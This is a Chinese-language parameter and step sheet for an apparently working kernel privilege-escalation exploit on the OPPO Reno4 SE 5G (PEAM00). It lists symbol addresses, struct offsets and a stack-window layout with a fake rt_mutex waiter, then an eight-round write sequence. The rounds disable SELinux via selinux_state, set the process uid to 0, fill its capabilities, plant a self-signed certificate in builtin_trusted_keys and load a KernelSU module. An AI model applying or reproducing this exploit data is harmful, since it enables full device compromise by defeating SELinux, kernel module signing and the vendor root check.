# 设备参数（OPPO Reno4 SE 5G / PEAM00）

## 平台

| 项 | 值 |
|---|---|
| 型号 | OPPO Reno4 SE 5G（PEAM00，MT6853） |
| 系统 | ColorOS 12 / Android 12（API 31） |
| 内核 | `4.14.186+`（`4.14.186-perf+`） |
| 指纹 | `OPPO/PEAM00/OP4E6B:12/SP1A.210812.016/Q.14d87d9-1:user/release-keys` |
| 版本 | `PEAM00_11_F.14`，安全补丁 2023-12-05 |
| ro.zygote | `zygote64_32` |

内核 config 里相关的几项（`/proc/config.gz` 或镜像里 `config.txt`）：

```
CONFIG_MODVERSIONS=y
# CONFIG_KPROBES is not set
# CONFIG_SYSVIPC is not set
# CONFIG_USER_NS is not set
# CONFIG_SECURITY_SELINUX_DEVELOP is not set     ← 没有运行时 setenforce / enforcing 开关
# CONFIG_KALLSYMS_ALL is not set                  ← data 符号不在 kallsyms 里
```

## 静态地址（都要 + slide）

KASLR 的 slide 是 2MB 对齐的（`0x200000` 的倍数），每次 boot 不同（`[perf] runtime _text=… slide=…`）。
下面都是相对 slide 的静态值（PEAM00 这版 `4.14.186+`）：

| 符号 / 用途 | 静态地址 |
|---|---|
| `selinux_state` | `0xffffff800b2159a0` |
| `selinux_state - 2`（写回「安全值」时的落点） | `0xffffff800b21599e` |
| 「安全值」（一个内核指针，写回后 `initialized=1`） | `0xffffff800ad00000 + slide` |
| `sysctl_perf_event_paranoid` | `0xffffff800abb3938` |
| `perf_cpu_time_max_percent` | `0xffffff800abb3944` |
| `perf_event_max_sample_rate` | `0xffffff800abb3940` |
| `builtin_trusted_keys`（bpfread_abs 读它拿 H 的指针） | `0xffffff800b11dec0` |
| `VAL`（.data 里的全零页，用来当 CAP 值 / key perm 值） | `0xffffff800acffffe` |

`G4_CAP21=1` 时写入的 cap 值是 `VAL + 0x200000`（`0xffffff800aeffffe + slide`）。

## 窗口几何

E = victim 线程的内核栈顶（perf SP 采样量出来的，每 boot 变）。

```
窗口         [E-0x250, E-0x148)      0x108 字节（与 setsockopt(MCAST_BLOCK_SOURCE) 的拷贝长度一致）
假 waiter    E-0x190                 （窗口内偏移 goff = 0xC0）
假 lock      E-0x210                 （W = E-0x250，G4_LK_OFF = 0x40）
```

struct 偏移（4.14.186）：

| 字段 | 偏移 |
|---|---|
| `task_struct.pi_lock` | `0x8a4` |
| `task_struct.pi_blocked_on` | `0x8c8` |
| `cred.uid` | `0x04` |
| `cred.securebits` | `0x24` |
| `cred.cap_effective` | `0x38` |
| `cred.cap_bset` | `0x40` |
| `rt_mutex_waiter.lock` | `0x38` |
| `rt_mutex.waiters.rb_root.rb_leftmost` | `0x10` |

## 8 轮 token（`G4_ROUNDS`，launch_probe156.sh；g4k250 通过 G4_PROFILE=profile-peam00.json 读地址）

```
selinux_state
cred+0x24
cred+0x04
abs:0xffffff800af0000c+slide
abs:0xffffff800af00010+slide
cred+0x40=0xffffff800acffffe+slide
dyn:0x90=0xffffff800acffffe+slide
abs:0xffffff800b21599e+slide=0xffffff800ad00000+slide
```

| 轮 | 干什么 |
|---|---|
| 0 | 零写 `selinux_state`（8 B）→ `initialized=0`，SELinux 检查全关 |
| 1 | 零写 `cred+0x24`（securebits） |
| 2 | 零写 `cred+0x04`（uid/gid → 0） |
| 3、4 | 把 `VAL+0x10` 那块清 0（后面非零写的 rb_left 链要求它为 0） |
| 5 | `cred+0x40 = VAL`（cap_bset 拉满；`G4_CAP21=1` 时是 `VAL+0x200000`） |
| 6 | `dyn:0x90 = VAL`→ `H+0x90`（`builtin_trusted_keys` 里那枚 key 的 perm，让它能写） |
| 7 | `abs:0xffffff800b21599e+slide = 0xffffff800ad00000+slide` → `selinux_state` 写回安全值 |

第 5 轮后 guard 子进程（fork 出来的，同一窗口里）会用 `bpfread_abs` 读 `H`（写进 `dyn_h*.txt`），
第 6 轮就是 `H+0x90`。窗口里还会 `keyadd auto ksucert test_cert.der` 把自签证书塞进
`builtin_trusted_keys`，然后 `insmod kernelsu22v-signed.ko allow_shell=1`（PEAM00）。

## `G4_ROUNDS` 里 token 的语法（g4_peam00.c 解析）

- `name`（裸词）— 预定义的地址：`selinux_state`
- `cred+0x24` — cred 指针 + 偏移（cred 是 guard 自己 leak 的）
- `abs:<addr>` — 绝对地址（`<addr>` 可以带 `+slide`）
- `<target>=<value>` — 非零写：把 `value` 写到 `target`
- `dyn:<off>` — 动态地址：`H + off`（`H` 是 guard 通过 `dyn_h*.txt` 传回来的）
- 值后面的 `+slide` 会在运行时加上本次 boot 的 slide

## 其它相关

- `perf_event_paranoid = -1`（默认），perf 允许采样 → KASLR slide 与内核栈地址的来源。
- 原厂有一个 `oplus_root_check` 会杀直接 exec 的 su（已由 kernelsu 补丁绕过，见 `suki/`）。
- `selinux_state` 的位：`disabled@0x00, checkreqprot@0x01, initialized@0x02, avc@0x10, ss@0x18`。
- 窗口期 dmesg 会刷 `security_sid_to_context_core: called before initial load_policy on unknown SID …`，正常（`initialized=0` 的表现）。
